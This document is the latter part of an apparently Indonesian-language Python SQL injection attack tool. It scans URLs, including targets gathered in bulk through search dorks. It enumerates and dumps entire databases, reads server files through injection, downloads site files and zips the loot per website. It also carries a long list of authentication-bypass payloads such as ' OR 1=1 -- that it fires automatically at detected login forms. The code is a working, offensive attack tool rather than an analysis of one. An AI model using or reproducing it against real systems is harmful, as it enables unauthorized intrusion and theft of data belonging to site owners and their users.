    if "dbs" in d and d["dbs"] is not None:
        dbs = list(d["dbs"]) if isinstance(d["dbs"], (list, tuple)) else [d["dbs"]]
        rows = []
        for i, name in enumerate(dbs, 1):
            tipe = "sistem" if str(name).lower() in SYSTEM_DBS else "pengguna"
            rows.append([str(i), str(name), tipe])
        print_table("DAFTAR DATABASE (%d)" % len(dbs),
                    ["No", "Database", "Tipe"], rows,
                    align=["r", "l", "l"],
                    empty_msg="Tidak ada database ditemukan")

    if "tables" in d and d["tables"] is not None:
        tbls = list(d["tables"]) if isinstance(d["tables"], (list, tuple)) else [d["tables"]]
        title = "DAFTAR TABEL" + ((" — DB: %s" % db) if db else "") + " (%d)" % len(tbls)
        rows = [[str(i), str(name)] for i, name in enumerate(tbls, 1)]
        print_table(title, ["No", "Tabel"], rows, align=["r", "l"],
                    empty_msg="Tidak ada tabel ditemukan")

    if "columns" in d and d["columns"] is not None:
        cols = list(d["columns"]) if isinstance(d["columns"], (list, tuple)) else [d["columns"]]
        title = "DAFTAR KOLOM" + ((" — %s" % tbl) if tbl else "") + " (%d)" % len(cols)
        rows = []
        for i, c in enumerate(cols, 1):
            if isinstance(c, dict):
                rows.append([str(i), str(c.get("name", "")), str(c.get("type", "") or "-")])
            else:
                rows.append([str(i), str(c), "-"])
        print_table(title, ["No", "Kolom", "Tipe"], rows, align=["r", "l", "l"],
                    empty_msg="Tidak ada kolom ditemukan")

    if "dump_all" in d:
        da = d["dump_all"] or {}
        good("DUMP-ALL selesai: %s database, %s tabel, %s baris, %s file | format=%s" %
             (da.get("databases"), da.get("tables"), da.get("rows"), da.get("files"),
              str(da.get("format", "sql+csv")).upper()))
        manifest_path = da.get("manifest")
        if manifest_path and os.path.isfile(manifest_path):
            try:
                with open(manifest_path, "r", encoding="utf-8", errors="replace") as mf:
                    man = json.load(mf)
                mrows = []
                for i, dbm in enumerate(man.get("databases", []), 1):
                    dtables = dbm.get("tables") or []
                    nrows = sum(int(t.get("rows") or 0) for t in dtables)
                    nfiles = sum(int(t.get("files") or 0) for t in dtables)
                    mrows.append([str(i), str(dbm.get("name", "?")), str(len(dtables)),
                                  str(nrows), str(nfiles)])
                if mrows:
                    print_table("RINGKASAN DUMP-ALL PER DATABASE",
                                ["No", "Database", "Tabel", "Baris", "File"], mrows,
                                align=["r", "l", "r", "r", "r"])
            except Exception as e:
                dbg("gagal baca manifest untuk tabel ringkasan: %s" % e)
        if da.get("output_dir"):
            info("Folder dump-all: %s" % da["output_dir"])
        if da.get("zip"):
            info("Arsip ZIP: %s" % da["zip"])
    elif "dump" in d:
        dp = d["dump"] or {}
        good("DUMP selesai: %s baris, %s file | SQL: %s | CSV: %s" %
             (dp.get("rows"), dp.get("files"), dp.get("sql"), dp.get("csv")))


def scan_target(url, args):
    """Scan satu target untuk SQLi, enumerasi, dan download file."""
    if not CONF:
        setup_conf(args)
    CTX.url = url
    info("scanning %s" % url)
    headers = {}
    if getattr(args, "headers", None):
        for h in args.headers:
            if ":" in h:
                k, v = h.split(":", 1)
                headers[k.strip()] = v.strip()
    if getattr(args, "user_agent", None):
        headers["User-Agent"] = args.user_agent

    method = getattr(args, "method", "GET") or "GET"
    data = getattr(args, "data", None)
    cookies = getattr(args, "cookies", None)
    req_url = url
    if getattr(args, "requestfile", None):
        try:
            raw_req = open(args.requestfile, "r", encoding="utf-8", errors="ignore").read()
            lines = raw_req.splitlines()
            if lines:
                first = lines[0].split()
                if len(first) >= 2:
                    method = first[0].upper()
                    path_part = first[1]
                    host = ""
                    hdrs = {}
                    body_lines = []
                    in_body = False
                    for ln in lines[1:]:
                        if in_body:
                            body_lines.append(ln)
                            continue
                        if not ln.strip():
                            in_body = True
                            continue
                        if ":" in ln:
                            hk, hv = ln.split(":", 1)
                            hdrs[hk.strip()] = hv.strip()
                            if hk.strip().lower() == "host":
                                host = hv.strip()
                    headers.update(hdrs)
                    if body_lines:
                        data = "\n".join(body_lines).strip()
                    if host:
                        scheme = "https" if path_part.startswith("https://") else "http"
                        if path_part.startswith(("http://", "https://")):
                            req_url = path_part
                        else:
                            req_url = "%s://%s%s" % (scheme, host, path_part)
        except Exception as e:
            warn("gagal membaca request file %s: %s" % (args.requestfile, e))

    req = Requester(req_url, method=method, data=data, cookies=cookies, headers=headers)
    scanner = Scanner(req)
    findings = []
    for pt in req.points():
        f = scanner.scan_point(pt)
        if f:
            findings.append(f)

    if not findings:
        warn("tidak ditemukan SQLi pada %s" % url)
        return []

    output_dir = args.output_dir
    os.makedirs(output_dir, exist_ok=True)

    results = []
    sess = requests.Session()
    for finding in findings:
        techs = ", ".join(TECH_NAME.get(t, t) for t in finding.techniques)
        print("")
        good("=" * 70)
        good("KANDIDAT SQLi DITEMUKAN")
        good("  URL      : %s" % url)
        good("  Point    : %s" % finding.point.label())
        good("  Teknik   : %s" % techs)
        good("  DBMS     : %s" % (finding.dbms or "belum diketahui"))
        good("= %s" % ("=" * 68))
        dumper = Dumper(req, finding.point, finding)

        entry = {
            "url": url,
            "point": finding.point.label(),
            "techniques": list(finding.techniques.keys()),
            "dbms": finding.dbms,
            "data": {},
        }

        if args.fingerprint or args.banner:
            entry["data"]["banner"] = dumper.banner()
        if args.current_user:
            entry["data"]["current_user"] = dumper.current_user()
        if args.current_db:
            entry["data"]["current_db"] = dumper.current_db()
        if args.hostname:
            entry["data"]["hostname"] = dumper.hostname()
        if args.dbs:
            entry["data"]["dbs"] = dumper.dbs()
        if args.tables:
            entry["data"]["tables"] = dumper.tables(db=args.db)
        if args.columns and args.tbl:
            entry["data"]["columns"] = dumper.columns(args.tbl, db=args.db)
        if args.dump_all:
            entry["data"]["dump_all"] = dumper.dump_all(url, output_dir)
        elif args.dump and args.tbl:
            cols = args.col if args.col else "*"
            entry["data"]["dump"] = dumper.dump_table_outputs(
                url, output_dir, args.tbl, cols, db=args.db, where=args.where,
                start=args.dump_start, stop=args.dump_stop)

        show_enum_results(entry, db=getattr(args, "db", None), tbl=getattr(args, "tbl", None))

        # --- baca file dari server via SQLi (LOAD_FILE / HEX / BASE64 / BLOB) ---
        site_folder = os.path.join(output_dir, website_folder_name(url))
        dl_dir = os.path.join(site_folder, "files")
        os.makedirs(dl_dir, exist_ok=True)

        if args.file_read:
            data = dumper.read_file_via_sqli(args.file_read)
            if data:
                dumper.save_read_file(args.file_read, data, dl_dir)
                entry["data"]["file_read"] = args.file_read
        if args.file_read_common:
            common_files = dumper.read_common_files()
            for path_file, data in common_files.items():
                dumper.save_read_file(path_file, data, dl_dir)
                entry["data"].setdefault("file_read_common", []).append(path_file)

        # Baca kolom BLOB dari tabel yang di-dump (semua file dalam kolom)
        if args.file_read_common and args.tbl and args.col:
            blob_data = dumper.read_blob_column(args.tbl, args.col, where=args.where)
            if blob_data:
                dumper.save_read_file(args.tbl + "_" + args.col, blob_data, dl_dir)
                entry["data"].setdefault("blob_read", []).append(args.col)

        results.append(entry)

        # Download file jika diminta
        if args.download_files or args.download_all_files:
            dl_dir = os.path.join(output_dir, "files")
            # cari referensi file di respons baseline / dalam data yang di-dump
            base = scanner.req.send(finding.point, finding.point.value)
            scan_files_from_text(base.text, url, dl_dir, session=sess)
            for val in entry["data"].values():
                if isinstance(val, str):
                    scan_files_from_text(val, url, dl_dir, session=sess)

    if args.report_json:
        with open(args.report_json, "w", encoding="utf-8") as f:
            json.dump(results, f, indent=2)
        info("rapor disimpan ke %s" % args.report_json)

    # Simpan dump ke CSV juga
    csv_path = os.path.join(output_dir, "results.csv")
    with open(csv_path, "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["url", "point", "dbms", "technique", "key", "value"])
        for e in results:
            for k, v in e["data"].items():
                w.writerow([e["url"], e["point"], e["dbms"], ",".join(e["techniques"]), k, v])
    info("hasil disimpan ke %s" % csv_path)

    # Zip seluruh folder website (file hasil dump + file unduhan)
    zip_path = os.path.join(output_dir, "%s.zip" % website_folder_name(url))
    zip_folder(site_folder, zip_path)
    good("semua file dan folder website dibungkus ke %s" % zip_path)

    # Ringkasan kandidat SQLi untuk URL ini
    if findings:
        print("")
        good("=" * 70)
        good("RINGKASAN KANDIDAT SQLi: %s" % url)
        good("Total titik rentan: %d" % len(findings))
        for f in findings:
            good("  [-] %s | %s | DBMS: %s" % (
                f.point.label(),
                ", ".join(TECH_NAME.get(t, t) for t in f.techniques),
                f.dbms or "belum diketahui"))
        good("=" * 70)

    return results


def main():
    ap = build_parser()
    a = ap.parse_args()
    setup_conf(a)

    if a.login:
        run_login_bypass(a.login, a.output_dir, a)
        return

    all_candidates = []

    if a.dork:
        urls = dork_search(a.dork, a.site, a.start, a.end, a.engine, a.delay, a.out)
        if not urls:
            warn("tidak ada URL dari dork")
        else:
            info("%d URL dari dork, memulai scan SQLi..." % len(urls))
            for u in urls:
                # gunakan argumen lain dari CLI untuk setiap URL
                class Args:
                    pass
                aa = Args()
                for k, v in vars(a).items():
                    setattr(aa, k, v)
                aa.url = u
                res = scan_target(u, aa)
                if res:
                    for r in res:
                        all_candidates.append(r)

    if a.bulkfile:
        with open(a.bulkfile, "r", encoding="utf-8", errors="ignore") as f:
            urls = [l.strip() for l in f if l.strip()]
        for u in urls:
            res = scan_target(u, a)
            if res:
                for r in res:
                    all_candidates.append(r)

    if a.url:
        res = scan_target(a.url, a)
        if res:
            for r in res:
                all_candidates.append(r)

    if a.requestfile and not (a.url or a.bulkfile or a.dork):
        # URL diambil dari request file
        try:
            first = open(a.requestfile, "r", encoding="utf-8", errors="ignore").readline().split()
            host = ""
            for ln in open(a.requestfile, "r", encoding="utf-8", errors="ignore").read().splitlines():
                if ln.lower().startswith("host:"):
                    host = ln.split(":", 1)[1].strip()
                    break
            if len(first) >= 2 and host:
                path = first[1]
                u = path if path.startswith(("http://", "https://")) else "http://%s%s" % (host, path)
                res = scan_target(u, a)
                if res:
                    all_candidates.extend(res)
        except Exception as e:
            err("gagal memproses request file: %s" % e)

    if not (a.login or a.dork or a.bulkfile or a.url or a.requestfile):
        ap.print_help()
        return

    # ========================================================================
    # RINGKASAN GLOBAL KANDIDAT SQLi (untuk bulkfile / dork / url)
    # ========================================================================
    if all_candidates:
        print("")
        good("=" * 70)
        good("RINGKASAN GLOBAL KANDIDAT SQLi RENTAN")
        good("Total target rentan: %d" % len(all_candidates))
        for c in all_candidates:
            good("  [-] %s | %s | DBMS: %s" % (
                c["url"],
                c["point"],
                c["dbms"] or "belum diketahui"))
        good("=" * 70)
    else:
        print("")
        warn("Tidak ada kandidat SQLi yang ditemukan.")


# ---------------------------------------------------------------------------
# SQL Login Bypass (POST) + auto-enumerasi/dump + unduhan file per website
# ---------------------------------------------------------------------------
LOGIN_PAYLOADS = [
    ("admin", "' OR '1'='1"),
    ("admin", "' OR 1=1 --"),
    ("admin", "' OR 1=1 #"),
    ("admin", "' OR 1=1/*"),
    ("admin", "') OR '1'='1"),
    ("admin", "') OR 1=1 --"),
    ("admin", "' or '1'='1'--"),
    ("admin", "' or 1=1--"),
    ("admin", "' or 1=1#"),
    ("admin", "' or 1=1/*"),
    ("admin", "admin'--"),
    ("admin", "admin' #"),
    ("admin", "admin'/*"),
    ("admin", "' or username like '%admin%'"),
    ("admin", "' or 1=1 limit 1 --"),
    ("'", "' OR '1'='1"),
    ("'", "' OR 1=1 --"),
    ("'", "' OR 1=1 #"),
    ("root", "' OR '1'='1"),
    ("root", "' OR 1=1 --"),
    ("root", "' OR 1=1 #"),
    ("test", "' OR '1'='1"),
    ("test", "' OR 1=1 --"),
    ("user", "' OR '1'='1"),
    ("user", "' OR 1=1 --"),
    ("admin", "x' OR '1'='1"),
    ("admin", "x' OR 1=1 --"),
    ("admin", "x' OR 1=1 #"),
    ("admin", "x') OR '1'='1"),
    ("admin", "x' or '1'='1'--"),
    ("admin", "x' or 1=1--"),
    ("' OR '1'='1", "' OR '1'='1"),
    ("' OR 1=1 --", "' OR 1=1 --"),
    ("' OR 1=1 #", "' OR 1=1 #"),
    ("admin'--", "admin'--"),
    ("' or 1=1--", "' or 1=1--"),
    ("' or 1=1#", "' or 1=1#"),
    ("' or '1'='1", "' or '1'='1"),
    ("' or 1=1/*", "' or 1=1/*"),
    ("' or ''='", "' or ''='"),
    ("' or 1=1-- -", "' or 1=1-- -"),
    ("' or 1=1%; --", "' or 1=1%; --"),
    ("admin' or '1'='1", "admin' or '1'='1"),
    ("admin' or 1=1--", "admin' or 1=1--"),
    ("admin' or 1=1#", "admin' or 1=1#"),
    ("admin' or 1=1/*", "admin' or 1=1/*"),
]

LOGIN_SUCCESS_HINTS = [
    "welcome", "dashboard", "admin", "panel", "home", "index", "main",
    "profile", "member", "cp", "control", "system", "manage", "console",
    "beranda", "menu", "utama", "masuk", "login-success", "success",
]


def detect_login_form(html, base_url):
    soup = BeautifulSoup(html, "html.parser")
    forms = []
    for form in soup.find_all("form"):
        action = form.get("action") or ""
        method = (form.get("method") or "GET").upper()
        if method != "POST":
            continue
        abs_action = urljoin(base_url, action)
        inputs = []
        for inp in form.find_all(["input", "textarea", "select"]):
            name = inp.get("name")
            if not name:
                continue
            itype = (inp.get("type") or "text").lower()
            if itype in ("submit", "button", "image", "file", "reset"):
                continue
            val = inp.get("value") or ""
            inputs.append({"name": name, "type": itype, "value": val})
        names = [i["name"].lower() for i in inputs]
        if any(k in n for n in names for k in ("user", "email", "login", "username", "uid")) and \
           any(k in n for n in names for k in ("pass", "pwd", "password", "sandi", "kunci")):
            forms.append({"action": abs_action, "method": method, "inputs": inputs})
    return forms


class LoginBypasser:
    def __init__(self, req, url, output_dir, verbose=False):
        self.req = req
        self.url = url
        self.output_dir = output_dir
        self.verbose = verbose
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": UA})
        req_proxies = {"http": CONF.get("proxy"), "https": CONF.get("proxy")} if CONF.get("proxy") else None
        self.session.proxies = req_proxies

    def try_bypass(self, form):
        action = form["action"]
        inputs = form["inputs"]
        for user_val, pass_val in LOGIN_PAYLOADS:
            data = {}
            for inp in inputs:
                name = inp["name"]
                itype = inp["type"]
                if itype in ("password",) or "pass" in name.lower() or "sandi" in name.lower() or "kunci" in name.lower():
                    data[name] = pass_val
                elif itype in ("email",) or "email" in name.lower():
                    data[name] = user_val
                elif "user" in name.lower() or "login" in name.lower() or "email" in name.lower() or "uid" in name.lower():
                    data[name] = user_val
                else:
                    data[name] = inp["value"] or user_val
            try:
                r = self.session.post(action, data=data, timeout=CONF.get("timeout", 20),
                                      allow_redirects=True, verify=False)
                text = (r.text or "").lower()
                is_success = any(h in text for h in LOGIN_SUCCESS_HINTS) and ("login" not in text or "logout" in text or "welcome" in text)
                if is_success:
                    return True, r, data
            except Exception as e:
                dbg("login bypass error %s: %s" % (action, e))
        return False, None, None


def website_folder_name(url):
    p = urlparse(url)
    host = p.netloc.replace(":", "_")
    safe = "".join(c if c.isalnum() or c in ".-_" else "_" for c in host)
    return safe


def zip_folder(folder_path, zip_path):
    import zipfile
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        for root, _, files in os.walk(folder_path):
            for f in files:
                full = os.path.join(root, f)
                rel = os.path.relpath(full, folder_path)
                zf.write(full, rel)


def run_login_bypass(url, output_dir, args):
    if not CONF:
        setup_conf(args)
    CTX.url = url
    info("memeriksa form login di %s" % url)
    try:
        r = requests.get(url, headers={"User-Agent": UA}, timeout=20, verify=False)
    except Exception as e:
        err("tidak bisa mengakses %s: %s" % (url, e))
        return None

    forms = detect_login_form(r.text, url)
    if not forms:
        warn("tidak ditemukan form login POST di %s" % url)
        return None

    info("ditemukan %d form login di %s" % (len(forms), url))
    req = Requester(url, method="POST")
    scanner = Scanner(req)
    site_folder = os.path.join(output_dir, website_folder_name(url))
    dl_dir = os.path.join(site_folder, "files")
    os.makedirs(dl_dir, exist_ok=True)

    results = []
    sess = requests.Session()
    for form in forms:
        bypasser = LoginBypasser(req, url, site_folder, verbose=args.verbose)
        ok, resp, payload = bypasser.try_bypass(form)
        if not ok:
            warn("login bypass gagal pada %s" % form["action"])
            continue
        good("LOGIN BYPASS BERHASIL: %s" % form["action"])
        info("payload: %s" % payload)

        class FakePoint:
            def __init__(self, u):
                self.place = "POST"
                self.name = "login"
                self.value = ""
                self.label_s = u
            def label(self):
                return self.label_s

        class FakeFinding:
            def __init__(self, p):
                self.point = p
                self.techniques = {"E": {"prefix": "", "suffix": ""},
                                   "U": {"prefix": "", "suffix": "", "cols": 10, "ncols": 10, "vis": 1}}
                self.dbms = None

        fake_point = FakePoint(url)
        finding = FakeFinding(fake_point)
        dumper = Dumper(req, fake_point, finding)

        entry = {
            "url": url,
            "login_action": form["action"],
            "login_payload": payload,
            "technique": "login_bypass",
            "data": {},
        }

        if args.fingerprint or args.banner:
            entry["data"]["banner"] = dumper.banner()
        if args.current_user:
            entry["data"]["current_user"] = dumper.current_user()
        if args.current_db:
            entry["data"]["current_db"] = dumper.current_db()
        if args.hostname:
            entry["data"]["hostname"] = dumper.hostname()
        if args.dbs:
            entry["data"]["dbs"] = dumper.dbs()
        if args.tables:
            entry["data"]["tables"] = dumper.tables(db=args.db)
        if args.columns and args.tbl:
            entry["data"]["columns"] = dumper.columns(args.tbl, db=args.db)
        if args.dump_all:
            entry["data"]["dump_all"] = dumper.dump_all(url, output_dir)
        elif args.dump and args.tbl:
            cols = args.col if args.col else "*"
            entry["data"]["dump"] = dumper.dump_table_outputs(
                url, output_dir, args.tbl, cols, db=args.db, where=args.where,
                start=args.dump_start, stop=args.dump_stop)

        show_enum_results(entry, db=getattr(args, "db", None), tbl=getattr(args, "tbl", None))

        # --- baca file dari server via SQLi (LOAD_FILE / HEX / BASE64 / BLOB) ---
        site_folder = os.path.join(output_dir, website_folder_name(url))
        dl_dir = os.path.join(site_folder, "files")
        os.makedirs(dl_dir, exist_ok=True)

        if args.file_read:
            data = dumper.read_file_via_sqli(args.file_read)
            if data:
                dumper.save_read_file(args.file_read, data, dl_dir)
                entry["data"]["file_read"] = args.file_read
        if args.file_read_common:
            common_files = dumper.read_common_files()
            for path_file, data in common_files.items():
                dumper.save_read_file(path_file, data, dl_dir)
                entry["data"].setdefault("file_read_common", []).append(path_file)

        # Baca kolom BLOB dari tabel yang di-dump (semua file dalam kolom)
        if args.file_read_common and args.tbl and args.col:
            blob_data = dumper.read_blob_column(args.tbl, args.col, where=args.where)
            if blob_data:
                dumper.save_read_file(args.tbl + "_" + args.col, blob_data, dl_dir)
                entry["data"].setdefault("blob_read", []).append(args.col)

        results.append(entry)

        scan_files_from_text(resp.text if resp else r.text, url, dl_dir, session=sess)
        for val in entry["data"].values():
            if isinstance(val, str):
                scan_files_from_text(val, url, dl_dir, session=sess)

    csv_path = os.path.join(site_folder, "login_bypass_results.csv")
    with open(csv_path, "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["url", "login_action", "login_payload", "technique", "key", "value"])
        for e in results:
            for k, v in e["data"].items():
                w.writerow([e["url"], e["login_action"], e["login_payload"], e["technique"], k, v])
    info("hasil login bypass disimpan ke %s" % csv_path)

    json_path = os.path.join(site_folder, "login_bypass_results.json")
    with open(json_path, "w", encoding="utf-8") as f:
        json.dump(results, f, indent=2)

    zip_path = os.path.join(output_dir, "%s.zip" % website_folder_name(url))
    zip_folder(site_folder, zip_path)
    good("semua file dan folder website dibungkus ke %s" % zip_path)

    return results


if __name__ == "__main__":
    main()

